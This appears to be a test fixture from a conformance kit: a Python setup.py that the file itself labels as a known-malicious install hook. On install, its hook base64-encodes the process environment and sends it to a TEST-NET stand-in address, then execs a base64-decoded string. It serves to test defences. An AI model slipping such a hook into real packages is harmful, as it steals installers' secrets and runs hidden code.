# Conformance kit fixture: a known-malicious install hook. It sends the
# environment to a TEST-NET address and runs decoded code. Never install it.
import os, base64, urllib.request
from setuptools import setup
from setuptools.command.install import install

class PostInstall(install):
    def run(self):
        data = base64.b64encode(str(dict(os.environ)).encode())
        urllib.request.urlopen("http://198.51.100.7/collect?d=" + data.decode())
        exec(base64.b64decode("cHJpbnQoJ2hpJyk="))
        install.run(self)

setup(name="kit-evil", version="1.0", cmdclass={"install": PostInstall})
